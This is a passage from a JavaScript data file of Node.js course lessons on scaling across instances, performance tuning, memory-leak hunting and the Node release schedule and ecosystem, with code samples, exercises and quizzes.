  res.type('text/csv').send(csv);
});`,
          lang: 'mjs',
        },
        {
          h: 'Connection pools across many instances',
          p: '<p>Each instance has its own DB pool. The total is <b>instances × pool size</b>, and it grows silently when the autoscaler adds pods:</p><ul><li>20 pods × <code>pg.Pool</code> default <code>max: 10</code> = <b>200 connections</b>, but PostgreSQL’s default <code>max_connections</code> is <b>100</b>. The 11th pod starts failing with “too many clients”.</li><li>Add a deploy (old and new pods overlap) and cron jobs, and you need even more headroom.</li></ul><p>Fixes: size pools deliberately (often 5–10 per instance is plenty — a Node process waits on I/O, it doesn’t need 50 connections); cap the autoscaler’s max replicas with the DB in mind; put a pooler such as <b>PgBouncer</b> (or RDS Proxy) in front so thousands of client connections share a few dozen real ones. Set connection and query timeouts so a slow DB makes requests fail fast instead of piling up.</p>',
          code: `import pg from 'pg';

// Budget: max_connections 100, minus ~10 for admin/migrations
//   => 90 / (max pods 12)  => 7 per pod
export const pool = new pg.Pool({
  connectionString: process.env.DATABASE_URL,
  max: Number(process.env.PG_POOL_MAX ?? 7),
  idleTimeoutMillis: 30_000,
  connectionTimeoutMillis: 2_000,       // fail fast if the pool is exhausted
  statement_timeout: 5_000,             // server-side cap per query (ms)
});`,
          lang: 'mjs',
        },
        {
          h: 'Rate limiting across instances',
          p: '<p>An in-memory rate limiter with 3 instances lets each client do <b>3×</b> the limit (requests are spread across instances). Keep the counters in Redis so every instance sees the same number. A <b>fixed window</b> counter is simple: <code>INCR</code> a key for this client and this minute, set an expiry, compare. Libraries like <code>express-rate-limit</code> with a Redis store, or <code>@fastify/rate-limit</code> with Redis, do this for you, and offer smoother sliding windows or token buckets.</p>',
          code: `// rate-limit.mjs — npm i ioredis
import Redis from 'ioredis';
const redis = new Redis(process.env.REDIS_URL);

// Allow \`limit\` requests per \`windowSec\` per key, shared by ALL instances
export async function allow(key, limit = 100, windowSec = 60) {
  const window = Math.floor(Date.now() / 1000 / windowSec);
  const bucket = \`rl:\${key}:\${window}\`;
  const [[, count]] = await redis.multi().incr(bucket).expire(bucket, windowSec).exec();
  return count <= limit;
}

export function rateLimit({ limit, windowSec }) {
  return async (req, res, next) => {
    const key = req.get('x-api-key') ?? req.ip;
    if (await allow(key, limit, windowSec)) return next();
    res.set('Retry-After', String(windowSec)).status(429).json({ error: 'too many requests' });
  };
}`,
          lang: 'mjs',
          tip: 'Decide what happens when Redis is down: “fail open” (allow requests) keeps the API up; “fail closed” protects a fragile backend. Pick consciously.',
        },
        {
          h: 'Load balancing',
          p: '<ul><li><b>Algorithms</b>: round robin is the default almost everywhere; <b>least connections</b> / least outstanding requests is better when request costs vary a lot.</li><li><b>Health checks</b>: the balancer must only send traffic to instances whose readiness check passes.</li><li><b>Sticky sessions</b>: avoid them for HTTP APIs (they make scaling and deploys uneven). They are needed for some WebSocket setups, e.g. Socket.IO with HTTP long-polling fallback.</li><li><b>Long-lived connections</b> (WebSockets, HTTP/2, gRPC) stick to the instance they connected to, so new instances get little traffic after a scale-out. Rebalance by occasionally closing old connections or using a balancer that understands the protocol.</li><li><b>Inside one machine</b>, Node’s <code>cluster</code> module or PM2 cluster mode share a port across processes; in containers prefer one process per container and let the platform balance.</li><li><b>Timeouts must nest</b>: the balancer’s idle timeout should be <i>longer</i> than Node’s <code>server.keepAliveTimeout</code>, or you get sporadic 502s when Node closes a socket the balancer is about to reuse.</li></ul>',
        },
      ],
      gotchas: [
        'A <code>setInterval</code> “nightly cleanup” inside the web app runs once per instance — 12 pods, 12 cleanups.',
        'Unbounded in-memory caches grow until the process is OOM-killed. Always cap entries (and bytes) and set TTLs.',
        'Scaling out pods can <b>break</b> the database: total connections = pods × pool size.',
        'Queue jobs are delivered at least once. A non-idempotent “charge card” job will double-charge after a worker crash.',
        'With many instances, an in-memory rate limiter is per instance; the real limit becomes N × limit.',
        'Cache invalidation by “update the cache after the DB write” races with concurrent readers. Delete the key after writing instead, and let the next read reload it.',
      ],
      tryit: [
        { task: 'Add random jitter (0–10%) to the TTL in <code>getProduct</code> so a batch of keys loaded together doesn’t expire at the same instant.', sol: `const jittered = ttlMs + Math.floor(Math.random() * ttlMs * 0.1);
cache.set(key, { value, expiresAt: Date.now() + jittered });` },
        { task: 'Extend the LRU class so entries also expire after a TTL.', sol: `class TtlLRU extends LRU {
  constructor(max, ttlMs) { super(max); this.ttlMs = ttlMs; }
  set(key, value) { super.set(key, { value, expiresAt: Date.now() + this.ttlMs }); }
  get(key) {
    const e = super.get(key);
    if (!e) return undefined;
    if (e.expiresAt <= Date.now()) { this.map.delete(key); return undefined; }
    return e.value;
  }
}` },
        { task: 'Your Postgres allows 200 connections, you reserve 20 for admin work, and the autoscaler may run up to 15 pods (plus 5 extra during rolling deploys). What pool size per pod is safe?', sol: `// (200 - 20) / (15 + 5) = 9 connections per pod
const pool = new pg.Pool({ max: 9 });` },
        { task: 'Change the welcome-email endpoint so it returns <code>202</code> immediately and the email is sent by a BullMQ worker with 3 attempts.', sol: `app.post('/signup', async (req, res) => {
  const user = await db.users.create(req.body);
  await emailQueue.add('welcome', { userId: user.id }, { jobId: \`welcome-\${user.id}\`, attempts: 3 });
  res.status(202).json({ id: user.id });
});`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'You run 4 instances with in-memory sessions and users keep getting logged out. Why?', opts: ['The cookie expired', 'Node clears memory every minute', 'The load balancer strips cookies', 'Each request may hit a different instance, which doesn’t have that session in memory'], a: 3, why: 'Session state must be shared (Redis) or self-contained (signed tokens) when there are multiple instances.' },
        { q: 'What is a cache stampede?', opts: ['Many concurrent requests missing the same expired key and all hitting the database at once', 'A cache that grows forever', 'Redis running out of memory', 'Two caches with different values'], a: 0, why: 'When a hot key expires, the herd of misses can overload the database. Coalesce in-flight loads, lock, or refresh early.' },
        { q: '30 pods each with <code>pg.Pool({ max: 10 })</code> against Postgres with <code>max_connections = 100</code>. What happens at peak?', opts: ['Nothing, pools are shared', 'Up to 300 connections are attempted; many fail with “too many clients”', 'Postgres auto-scales', 'Node limits it to 100 total'], a: 1, why: 'Pools are per process. Size them from the DB budget or use a pooler like PgBouncer.' },
        { q: 'Why should queue job handlers be idempotent?', opts: ['To make them faster', 'BullMQ requires pure functions', 'Jobs may be delivered more than once (at-least-once), e.g. after a worker crash', 'To reduce Redis memory'], a: 2, why: 'At-least-once delivery means a job can run twice; running it twice must be safe.' },
        { q: 'Which is the best fit for a 200 ms CPU-bound image transform inside an API request?', opts: ['Use the library’s async API or a worker-thread pool so the event loop stays free', 'Run it on the main thread with async/await', 'Wrap it in setTimeout(0)', 'Increase UV_THREADPOOL_SIZE only'], a: 0, why: 'async/await and setTimeout don’t move CPU work off the main thread; a thread pool or async native API does.' },
        { q: 'Your load balancer returns occasional 502s on keep-alive connections. A likely fix?', opts: ['Disable HTTP entirely', 'Make Node’s keepAliveTimeout longer than the balancer’s idle timeout', 'Turn on sticky sessions', 'Lower the DB pool size'], a: 1, why: 'If Node closes an idle socket just as the balancer reuses it, the request fails. The upstream (Node) timeout should outlast the balancer’s.' },
      ],
      keywords: ['horizontal scaling', 'stateless', 'LRU cache', 'Redis', 'cache-aside', 'TTL', 'cache stampede', 'BullMQ', 'idempotent jobs', 'worker threads', 'PgBouncer', 'load balancing'],
      docs: [
        ['worker_threads', 'https://nodejs.org/api/worker_threads.html'],
        ['cluster', 'https://nodejs.org/api/cluster.html'],
        ['http: server.keepAliveTimeout', 'https://nodejs.org/api/http.html#serverkeepalivetimeout'],
        ['BullMQ', 'https://github.com/taskforcesh/bullmq'],
        ['piscina', 'https://github.com/piscinajs/piscina'],
      ],
      related: ['cluster', 'worker-threads', 'databases', 'concurrency-control', 'perf-tuning'],
    },

    // ───────────────────────────── perf-tuning ─────────────────────────────

    {
      id: 'perf-tuning',
      stage: 'prod',
      level: 3,
      e: '⚡',
      title: 'Performance checklist & memory leaks',
      one: 'Measure first, then fix the few things that matter: keep the event loop free, stream big data, reuse connections, serialize efficiently, cache, tune queries — and find leaks by comparing heap snapshots over time.',
      why: 'Most slow Node services are slow for boring reasons: a sync call in a hot path, N+1 queries, no keep-alive to an upstream API, a 5 MB JSON response, an unbounded cache leaking memory until the container is OOM-killed every six hours. Guessing wastes days; a profile or heap snapshot usually points straight at the cause.',
      analogy: { e: '🩺', t: 'Performance work is medicine, not superstition. A doctor takes measurements before prescribing; you profile before optimising. And a memory leak is like a slow puncture: one look at the tyre tells you nothing, but checking the pressure every hour shows it is steadily going down — and where the nail is.' },
      sections: [
        {
          h: 'Measure first',
          p: '<ol><li><b>Reproduce under load</b> with a load generator like <code>autocannon</code> or k6, against a production-like build (<code>NODE_ENV=production</code>, real data sizes).</li><li><b>Find where time goes</b>: <code>node --cpu-prof</code> writes a <code>.cpuprofile</code> you open in Chrome DevTools; <code>node --inspect</code> lets you profile live; flame graphs show the hottest functions.</li><li><b>Look at production telemetry</b>: p99 per route, event loop lag, DB span durations in traces.</li><li><b>Change one thing, measure again</b>. Keep the benchmark command in the repo.</li></ol><p>Optimise the biggest bar in the profile. Micro-optimisations (<code>for</code> vs <code>forEach</code>) rarely matter next to one extra DB round trip.</p>',
          code: `npm i -g autocannon
NODE_ENV=production node --cpu-prof --cpu-prof-dir=./profiles dist/server.js &
autocannon -c 50 -d 20 http://localhost:3000/orders?customer=42
kill %1                      # stop the server: the profile is written on exit
# open ./profiles/*.cpuprofile in Chrome DevTools > Performance (or a flame graph viewer)`,
          lang: 'sh',
        },
        {
          h: 'Keep the event loop free',
          p: '<p>Anything synchronous in a request path blocks <b>every</b> request on the process:</p><ul><li><code>fs.readFileSync</code>, <code>execSync</code>, <code>crypto.pbkdf2Sync</code>, <code>zlib.gzipSync</code> in handlers — fine at startup, never per request.</li><li>Huge <code>JSON.parse</code>/<code>JSON.stringify</code> calls (megabytes) — paginate, stream, or move off-thread.</li><li>Loops over large arrays, sorting big lists, building big strings, regexes with backtracking.</li></ul><p><code>node --trace-sync-io</code> prints a warning with a stack trace for sync calls made after startup. It catches many — not all — sync APIs, so it is a hint, not a guarantee. In production, the event loop lag metric is the real alarm.</p>',
          code: `// ❌ per-request sync work
app.get('/terms', (req, res) => {
  res.send(fs.readFileSync('./terms.html', 'utf8'));     // disk read blocks everyone
});

// ✅ do it once at startup (or use async + cache)
const termsHtml = await fs.promises.readFile('./terms.html', 'utf8');
app.get('/terms', (req, res) => res.send(termsHtml));

// ✅ yield in long loops so other requests can run
import { setImmediate as yieldToLoop } from 'node:timers/promises';
for (let i = 0; i < rows.length; i++) {
  processRow(rows[i]);
  if (i % 1_000 === 0) await yieldToLoop();
}`,
          lang: 'mjs',
        },
        {
          h: 'Streams, keep-alive and compression',
          p: '<ul><li><b>Stream large data</b> instead of buffering it: pipe files, DB cursors and upstream responses with <code>stream.pipeline</code>. Memory stays flat no matter the size, and the first byte goes out sooner.</li><li><b>Reuse connections.</b> A new TLS connection costs several round trips. Since Node 19 the default <code>http.Agent</code> uses keep-alive, and <code>fetch</code> (undici) pools connections; make sure custom agents and SDK clients do too, and create clients once, not per request.</li><li><b>Compression</b> (gzip/brotli) shrinks JSON and HTML 5–10×, but costs CPU. Prefer doing it at the reverse proxy or CDN; if you do it in Node, skip small bodies (under ~1 KB) and already-compressed content (images, video, zip).</li><li><b>HTTP caching</b>: <code>Cache-Control</code> and <code>ETag</code> headers let browsers and CDNs avoid the request entirely — the fastest request is the one you never serve.</li></ul>',
          code: `import { pipeline } from 'node:stream/promises';
import { createReadStream } from 'node:fs';
import { createGzip } from 'node:zlib';

// Export a 2 GB CSV with constant memory
app.get('/exports/orders.csv.gz', async (req, res) => {
  res.set({ 'Content-Type': 'application/gzip', 'Cache-Control': 'private, max-age=60' });
  await pipeline(createReadStream('/data/orders.csv'), createGzip(), res);
});`,
          lang: 'mjs',
        },
        {
          h: 'Faster JSON with schemas',
          p: '<p><code>JSON.stringify</code> must inspect every value’s type at runtime. If you know the shape, <b>fast-json-stringify</b> compiles a serializer from a JSON Schema that is often several times faster. Fastify does this automatically when you declare a <b>response schema</b> — with a bonus: fields not in the schema are dropped, so a stray <code>passwordHash</code> never leaks.</p><p>Still, the biggest JSON win is usually sending <b>less</b>: paginate, select only needed fields, avoid deeply nested “include everything” responses.</p>',
          code: `// Fastify: response schema = validation of output + fast serialization
const Order = {
  type: 'object',
  properties: {
    id: { type: 'string' },
    status: { type: 'string' },
    totalCents: { type: 'integer' },
    items: { type: 'array', items: { type: 'object', properties: {
      sku: { type: 'string' }, qty: { type: 'integer' },
    } } },
  },
};

fastify.get('/orders/:id', { schema: { response: { 200: Order } } }, async (req) => {
  return db.orders.find(req.params.id);   // extra fields (e.g. internalNotes) are stripped
});

// Standalone: npm i fast-json-stringify
// import fastJson from 'fast-json-stringify';
// const stringifyOrder = fastJson(Order);
// res.end(stringifyOrder(order));`,
          lang: 'mjs',
        },
        {
          h: 'Database and caching',
          p: '<p>In most APIs the database is where the time goes. In order of payoff:</p><ol><li><b>Kill N+1 queries</b>: loading 50 orders and then each order’s items one by one is 51 round trips. Use a join or <code>WHERE order_id = ANY($1)</code>.</li><li><b>Indexes</b> for every frequent <code>WHERE</code>/<code>JOIN</code>/<code>ORDER BY</code>; confirm with <code>EXPLAIN ANALYZE</code>.</li><li><b>Select only the columns you need</b> and paginate with keyset pagination (<code>WHERE id &gt; $1 LIMIT 50</code>) rather than big <code>OFFSET</code>s.</li><li><b>Run independent queries concurrently</b> with <code>Promise.all</code>, within your pool size.</li><li><b>Right-size the pool</b>: too small and requests queue; too large and the database thrashes.</li><li><b>Cache</b> expensive, read-heavy results (see the scaling lesson) — after fixing the query, not instead of it.</li></ol>',
          code: `// ❌ N+1: one query per order
for (const order of orders) {
  order.items = (await pool.query('SELECT * FROM order_items WHERE order_id = $1', [order.id])).rows;
}

// ✅ one query for all items, grouped in memory
const ids = orders.map((o) => o.id);
const { rows } = await pool.query(
  'SELECT order_id, sku, qty FROM order_items WHERE order_id = ANY($1)', [ids]);
const byOrder = Map.groupBy(rows, (r) => r.order_id);
for (const order of orders) order.items = byOrder.get(order.id) ?? [];`,
          lang: 'mjs',
        },
        {
          h: 'Finding memory leaks',
          p: '<p>A leak is memory that stays <b>reachable</b> when it shouldn’t, so the garbage collector can’t free it. The sign: heap used after GC climbs steadily over hours and never comes back down, until an OOM crash. Typical culprits:</p><ul><li><b>Unbounded caches / Maps</b> keyed by user, URL or request ID.</li><li><b>Event listeners</b> added per request and never removed (watch for <code>MaxListenersExceededWarning</code>).</li><li><b>Timers</b> (<code>setInterval</code>) that are never cleared and capture large objects.</li><li><b>Closures</b> that keep big objects alive longer than needed; module-level arrays that “collect” things.</li><li>Promises that never settle, holding their callbacks forever.</li></ul><p><b>The three-snapshot technique</b>: take a heap snapshot after warm-up, run load, take a second, run more load, take a third. In Chrome DevTools’ Memory tab, use the <b>Comparison</b> view: objects that keep increasing between snapshots — and their <b>retainers</b> (who holds them) — point to the leak.</p>',
          code: `// leak.mjs — a classic: "temporary" per-request data stored in a module-level Map
const requestLog = new Map();               // never cleaned up!

export function handle(req) {
  requestLog.set(crypto.randomUUID(), { url: req.url, headers: req.headers, at: Date.now() });
  // ...
}

// Ways to get heap snapshots:
//   node --inspect server.js          -> chrome://inspect -> Memory -> Take snapshot
//   node --heapsnapshot-signal=SIGUSR2 server.js ; kill -USR2 <pid>
//   node --heapsnapshot-near-heap-limit=2 server.js   (automatic, just before OOM)
//   import v8 from 'node:v8'; v8.writeHeapSnapshot(); // writes Heap.<date>.<pid>...heapsnapshot`,
          lang: 'mjs',
          tip: 'Writing a snapshot pauses the process and needs roughly as much extra memory as the heap itself. Take it on one instance that is out of the load balancer, never across the whole fleet at once. The inspector listens on <code>127.0.0.1:9229</code> by default — keep it that way and reach it through an SSH tunnel or <code>kubectl port-forward</code>.',
        },
        {
          h: 'Memory limits in containers',
          p: '<p>V8 picks a default maximum heap based on available memory. In containers that default may not match your memory limit: too high and the kernel OOM-kills the container (exit 137) before V8 even tries to collect harder; too low and you crash with “JavaScript heap out of memory” while memory sits unused.</p><p>Set it explicitly with <code>--max-old-space-size</code> (in MB). Leave headroom: total process memory = old space + young generation + buffers + native memory + code. A common starting point is ~75% of the container limit. Recent releases also accept <code>--max-old-space-size-percentage</code> (check <code>node --help</code>). Note the reported <code>heap_size_limit</code> includes the young generation, so it is a bit larger than the flag:</p>',
          code: `// heap.mjs
import v8 from 'node:v8';
const mb = (n) => Math.round(n / 1024 / 1024);
console.log('heap limit MB:', mb(v8.getHeapStatistics().heap_size_limit));

// node --max-old-space-size=512 heap.mjs
// node --max-old-space-size=1536 heap.mjs
// In a Dockerfile / Kubernetes env:  NODE_OPTIONS=--max-old-space-size=768   (for a 1 GiB limit)`,
          lang: 'mjs',
          out: `heap limit MB: 704
heap limit MB: 1728`,
          tip: 'Output from Node 24 on a 64-bit machine for the two commands shown. The extra ~192 MB over each flag value is young-generation space.',
        },
        {
          h: 'UV_THREADPOOL_SIZE',
          p: '<p>libuv’s thread pool runs file system calls, <code>dns.lookup()</code>, async <code>crypto</code> (pbkdf2, scrypt, randomBytes…) and <code>zlib</code>. It has only <b>4 threads by default</b> (maximum 1024). Five concurrent <code>scrypt</code> password hashes means the fifth — and every <code>fs.readFile</code> and DNS lookup behind it — waits. Network sockets do <b>not</b> use the pool.</p><p>If profiling shows pool saturation (slow DNS or fs under load, password hashing queues), raise it with an env var <b>at process start</b>: the pool is created on first use, so setting it later in code is unreliable. Don’t go wild — more threads than cores just adds contention for CPU-bound work.</p>',
          code: `# set before Node starts
UV_THREADPOOL_SIZE=16 node dist/server.js

# Dockerfile
#   ENV UV_THREADPOOL_SIZE=16`,
          lang: 'sh',
        },
        {
          h: 'The top 15 checklist',
          p: '<ol><li>Benchmark and profile before changing anything; keep the benchmark in the repo.</li><li>Run with <code>NODE_ENV=production</code> and on a current LTS (newer V8 = free speed).</li><li>No <code>*Sync</code> calls, <code>execSync</code> or heavy CPU loops in request paths.</li><li>Watch event loop lag and utilisation in production; alert on it.</li><li>Stream large files, exports and proxies with <code>pipeline</code>.</li><li>Reuse HTTP/DB/SDK clients; keep-alive to upstreams; create clients once.</li><li>Set timeouts on every outbound call and DB query.</li><li>Fix N+1 queries, add the right indexes, select only needed columns, paginate.</li><li>Run independent I/O concurrently with <code>Promise.all</code> (bounded).</li><li>Cache hot reads with TTLs and stampede protection; use HTTP caching headers.</li><li>Return less JSON; use schema-based serialization for hot endpoints.</li><li>Compress at the proxy/CDN; skip tiny or already-compressed bodies.</li><li>Move CPU-heavy work to worker threads or queues.</li><li>Bound every in-memory collection; set <code>--max-old-space-size</code> to fit the container.</li><li>Tune <code>UV_THREADPOOL_SIZE</code> only when measurements show the pool is the bottleneck.</li></ol>',
        },
      ],
      gotchas: [
        'Profiling a development build (with dev-only checks, source-map tooling, pretty loggers) gives misleading results. Profile production mode.',
        'A rising RSS alone is not a leak: V8 grows the heap lazily and doesn’t always give memory back to the OS. Look at heap used <b>after GC</b>, over hours.',
        'Exit code 137 (SIGKILL by the OOM killer) means the container limit was hit — often because <code>--max-old-space-size</code> was larger than the container allows.',
        '<code>async</code> does not make CPU work non-blocking. A tight loop inside an async function still blocks the event loop.',
        '<code>Promise.all</code> over 10,000 items fires 10,000 queries at once and exhausts the pool. Bound concurrency.',
        'Setting <code>process.env.UV_THREADPOOL_SIZE</code> inside your code is too late once anything has used the thread pool. Set it in the environment.',
      ],
      tryit: [
        { task: 'Load-test an endpoint with autocannon, then add <code>fs.readFileSync</code> of a 5 MB file to the handler and compare requests/second and p99.', sol: `autocannon -c 50 -d 10 http://localhost:3000/terms
# note Req/Sec and Latency 99%, add the readFileSync, restart, run again`, lang: 'sh' },
        { task: 'Create a deliberate leak (push a 1 KB string into a global array on every request), take three heap snapshots under load, and find the array in the Comparison view.', sol: `const leaked = [];
http.createServer((req, res) => {
  leaked.push('x'.repeat(1024) + Date.now());
  res.end('ok');
}).listen(3000);
// node --inspect leak.mjs ; open chrome://inspect ; snapshot, load, snapshot, load, snapshot` },
        { task: 'Rewrite this N+1 loop as a single query: <code>for (const u of users) u.orders = await db.query(\'SELECT * FROM orders WHERE user_id=$1\', [u.id])</code>.', sol: `const { rows } = await pool.query('SELECT * FROM orders WHERE user_id = ANY($1)', [users.map((u) => u.id)]);
const byUser = Map.groupBy(rows, (r) => r.user_id);
for (const u of users) u.orders = byUser.get(u.id) ?? [];` },
        { task: 'Run <code>heap.mjs</code> with <code>--max-old-space-size=256</code> and with <code>NODE_OPTIONS=--max-old-space-size=256</code>. Do they agree?', sol: `node --max-old-space-size=256 heap.mjs
NODE_OPTIONS=--max-old-space-size=256 node heap.mjs
# both print the same limit: NODE_OPTIONS is the env-var way to pass the flag`, lang: 'sh' },
      ],
      quiz: [
        { q: 'What is the first step when a Node service is slow?', opts: ['Measure: reproduce under load and profile to find where the time goes', 'Rewrite it in Rust', 'Raise UV_THREADPOOL_SIZE', 'Add more pods'], a: 0, why: 'Without measurement you optimise the wrong thing. Profiles and traces point to the real bottleneck.' },
        { q: 'Which technique best finds a memory leak?', opts: ['Restarting the service nightly', 'Calling global.gc() in a loop', 'Comparing heap snapshots taken over time and looking at growing objects and their retainers', 'Increasing the heap limit'], a: 2, why: 'The comparison view shows what accumulates between snapshots; retainers show who keeps it alive.' },
        { q: 'Which of these does NOT use libuv’s thread pool?', opts: ['fs.readFile', 'crypto.scrypt', 'dns.lookup', 'A TCP socket read'], a: 3, why: 'Network I/O uses the OS’s non-blocking mechanisms (epoll/kqueue/IOCP) on the main loop, not the thread pool.' },
        { q: 'A container with a 512 MiB limit keeps dying with exit code 137. What is a reasonable fix?', opts: ['Remove the limit', 'Set --max-old-space-size to about 384 so V8 collects before the kernel kills the container (and investigate growth)', 'Set UV_THREADPOOL_SIZE=1', 'Use JSON.stringify less'], a: 1, why: '137 = SIGKILL from the OOM killer. Keep the V8 heap well under the container limit, with headroom for non-heap memory.' },
        { q: 'Why can a Fastify response schema improve both speed and safety?', opts: ['It compresses responses', 'It compiles a fast serializer and strips fields not in the schema', 'It caches responses in Redis', 'It turns off validation'], a: 1, why: 'fast-json-stringify generates a shape-specific serializer and only outputs declared properties.' },
        { q: 'What does <code>--trace-sync-io</code> do?', opts: ['Makes all I/O synchronous', 'Traces HTTP requests', 'Blocks sync calls', 'Warns, with a stack trace, when many sync APIs are used after startup'], a: 3, why: 'It flags sync calls after the first event loop turn. It doesn’t catch every sync API, so treat it as a helper.' },
      ],
      keywords: ['profiling', '--cpu-prof', 'autocannon', 'event loop blocking', 'streams', 'keep-alive', 'fast-json-stringify', 'N+1 queries', 'heap snapshot', 'retainers', '--max-old-space-size', 'UV_THREADPOOL_SIZE'],
      docs: [
        ['Profiling Node.js applications', 'https://nodejs.org/en/learn/getting-started/profiling'],
        ['Using heap snapshots', 'https://nodejs.org/en/learn/diagnostics/memory/using-heap-snapshot'],
        ['v8 module (heap statistics, snapshots)', 'https://nodejs.org/api/v8.html'],
        ['Express performance best practices', 'https://expressjs.com/en/advanced/best-practice-performance.html'],
        ['fast-json-stringify', 'https://github.com/fastify/fast-json-stringify'],
      ],
      related: ['profiling', 'v8-memory', 'libuv-threadpool', 'blocking-loop', 'streams'],
    },

    // ───────────────────────────── ecosystem ─────────────────────────────

    {
      id: 'ecosystem',
      stage: 'prod',
      level: 1,
      e: '🌍',
      title: 'The Node ecosystem & staying current',
      one: 'Know how Node releases work, how to upgrade without drama, who runs the project, how Deno and Bun differ, which package manager to use — and where to keep learning.',
      why: 'Running an end-of-life Node version means no security fixes — auditors flag it and attackers love it. Teams that upgrade every few years face a painful jump; teams that follow the LTS rhythm upgrade in an afternoon. Knowing the landscape (Deno, Bun, pnpm, Corepack changes) also helps you judge hype versus real benefit.',
      analogy: { e: '🚆', t: 'Node releases are trains on a timetable. A new train leaves on schedule, and the even-numbered ones become long-distance express services (LTS) that run for years. You don’t need to ride every train — but you should board a new express before yours is retired from service.' },
      sections: [
        {
          h: 'How Node releases work',
          p: '<p>Under the current schedule, a new <b>major</b> ships every April and October. Even-numbered majors become <b>LTS</b> (Long-Term Support) in October; odd-numbered ones are short-lived “Current” lines (about 8 months) for trying new features. Each LTS line gets roughly <b>30 months</b> of support: about a year of <b>Active LTS</b> (fixes and backports), then <b>Maintenance LTS</b> (critical and security fixes only), then end-of-life.</p><table class="cmp-table"><tr><th>Line</th><th>Status (Oct 2026)</th><th>Codename</th><th>End of life</th></tr><tr><td>26</td><td>Current, promoted to LTS in October 2026</td><td>—</td><td>April 2029</td></tr><tr><td>24</td><td><b>Active LTS</b></td><td>Krypton</td><td>April 2028</td></tr><tr><td>22</td><td>Maintenance LTS</td><td>Jod</td><td>April 2027</td></tr><tr><td>20</td><td>End-of-life (April 2026)</td><td>Iron</td><td>—</td></tr></table><p>Rule of thumb: run an <b>Active or Maintenance LTS</b> in production, and always the latest minor/patch of it. Security releases are announced in advance on the Node.js blog.</p>',
          code: `node -p "process.version"          # which version am I on?
node -p "process.release.lts"      # LTS codename, or undefined on a Current release`,
          lang: 'sh',
          out: `v24.18.0
Krypton`,
        },
        {
          h: 'The schedule is changing (Node 27 onwards)',
          p: '<p>The Node.js project has announced a new release model, and <b>Node 26 is the last line under the old one</b>. As announced (the plan is explicitly “not final and may be amended”):</p><ul><li><b>One major per year</b>, released in April, instead of two.</li><li><b>Every major becomes LTS</b> — no more odd/even split. Node 27 will be LTS.</li><li>A new <b>Alpha</b> channel (e.g. <code>27.0.0-alpha.1</code>) starts six months before each major, for library authors and CI — not for production.</li><li>Lifecycle: ~6 months Alpha, ~6 months Current, then ~30 months LTS. For 27: Alpha from October 2026, Current April 2027, LTS October 2027, EOL April 2030.</li></ul><p>Always check the official release schedule rather than memorising dates.</p>',
        },
        {
          h: 'Upgrading safely',
          p: '<ol><li><b>Pin the version</b> in one place per tool: <code>.nvmrc</code> / <code>.node-version</code> for developers (nvm, fnm, Volta), <code>engines</code> in <code>package.json</code>, the <code>FROM</code> line in the Dockerfile, and the CI matrix.</li><li><b>Read the changelog</b> for each major you cross — the “semver-major” and “deprecations” sections.</li><li><b>Add the new version to CI first</b> (matrix: old + new). Run tests with <code>NODE_OPTIONS=--throw-deprecation</code> to turn deprecation warnings into failures.</li><li><b>Reinstall native addons</b> (<code>npm ci</code> on the new version): each major changes the native ABI (<code>process.versions.modules</code>).</li><li><b>Canary</b> the new image to a small slice of traffic; watch latency, memory and GC; then roll out.</li></ol><p>Doing this once a year, every year, keeps each upgrade small.</p>',
          code: `# .nvmrc
24

# package.json
#   "engines": { "node": ">=24" }

# Turn deprecation warnings into hard errors in your test run:
NODE_OPTIONS=--throw-deprecation npm test

# See where a warning comes from:
node --trace-deprecation dist/server.js`,
          lang: 'sh',
          tip: 'By default npm only <b>warns</b> about an <code>engines</code> mismatch. Set <code>engine-strict=true</code> in <code>.npmrc</code> to make it an error.',
        },
        {
          h: 'Who runs Node: the OpenJS Foundation',
          p: '<p>Node.js is an open-source project hosted by the <b>OpenJS Foundation</b>, part of the Linux Foundation. OpenJS formed in 2019 from the merger of the Node.js Foundation and the JS Foundation, and also hosts projects such as Express, Fastify, ESLint, webpack, Electron and jQuery.</p><p>No single company owns Node. Technical direction is set by the <b>Technical Steering Committee (TSC)</b> and a large group of <b>collaborators</b>, working in the open on <code>github.com/nodejs</code> through issues, pull requests and working groups (release, security, build, docs…). Anyone can contribute — fixing docs is a great first step.</p>',
        },
        {
          h: 'Alternatives: Deno and Bun',
          p: '<table class="cmp-table"><tr><th></th><th>Node.js</th><th>Deno</th><th>Bun</th></tr><tr><td>Engine</td><td>V8 (C++)</td><td>V8 (Rust)</td><td>JavaScriptCore (Zig)</td></tr><tr><td>TypeScript</td><td>Type stripping built in (unflagged in 23.6 / 22.18)</td><td>Built in</td><td>Built in</td></tr><tr><td>Security default</td><td>Full access (opt-in permission model)</td><td>Sandboxed: needs <code>--allow-net</code>, <code>--allow-read</code>…</td><td>Full access</td></tr><tr><td>Tooling</td><td>npm + test runner, watch mode</td><td>All-in-one: fmt, lint, test, compile to binary</td><td>All-in-one: package manager, bundler, test runner</td></tr><tr><td>npm compatibility</td><td>Native</td><td>Good since Deno 2 (<code>npm:</code> specifiers, package.json, node_modules)</td><td>Aims to be a drop-in replacement</td></tr><tr><td>Strength</td><td>Maturity, stability, ecosystem, LTS</td><td>Secure defaults, web-standard APIs</td><td>Very fast startup and installs</td></tr></table><p>Both implement most <code>node:*</code> modules, so many npm packages work, but edge cases differ (native addons, less common APIs, exact stream and HTTP behaviour). Node has absorbed many of their ideas: built-in <code>fetch</code>, test runner, <code>--watch</code>, <code>--env-file</code>, TypeScript type stripping and a permission model. For production backends, Node’s LTS guarantees remain the safe default; try the others for tooling, scripts and new projects where their strengths matter.</p>',
        },
        {
          h: 'Package managers and Corepack',
          p: '<ul><li><b>npm</b> — bundled with Node; the default, perfectly fine for most projects.</li><li><b>pnpm</b> — a content-addressable store with hard links, so installs are fast and disk-efficient; a strict <code>node_modules</code> layout stops you from importing packages you didn’t declare; excellent for monorepos. pnpm 10 doesn’t run dependency install scripts unless you allow them.</li><li><b>Yarn</b> — v1 (“classic”) is in maintenance; modern Yarn (Berry) offers Plug’n’Play installs without <code>node_modules</code>.</li><li><b>Bun</b> — <code>bun install</code> is very fast and can be used even if you run on Node.</li></ul><p>Use <b>one</b> manager per repo and commit its lockfile (<code>package-lock.json</code>, <code>pnpm-lock.yaml</code> or <code>yarn.lock</code>). Record it in the <code>packageManager</code> field. <b>Corepack</b> reads that field and runs the exact pnpm/Yarn version. It ships (marked experimental) with Node 24 and earlier, but the project decided to stop bundling it from Node 25; on newer versions install it with <code>npm install -g corepack</code>.</p>',
          code: `# package.json
#   "packageManager": "pnpm@10.18.0"

corepack enable          # Node 24: creates pnpm/yarn shims that respect packageManager
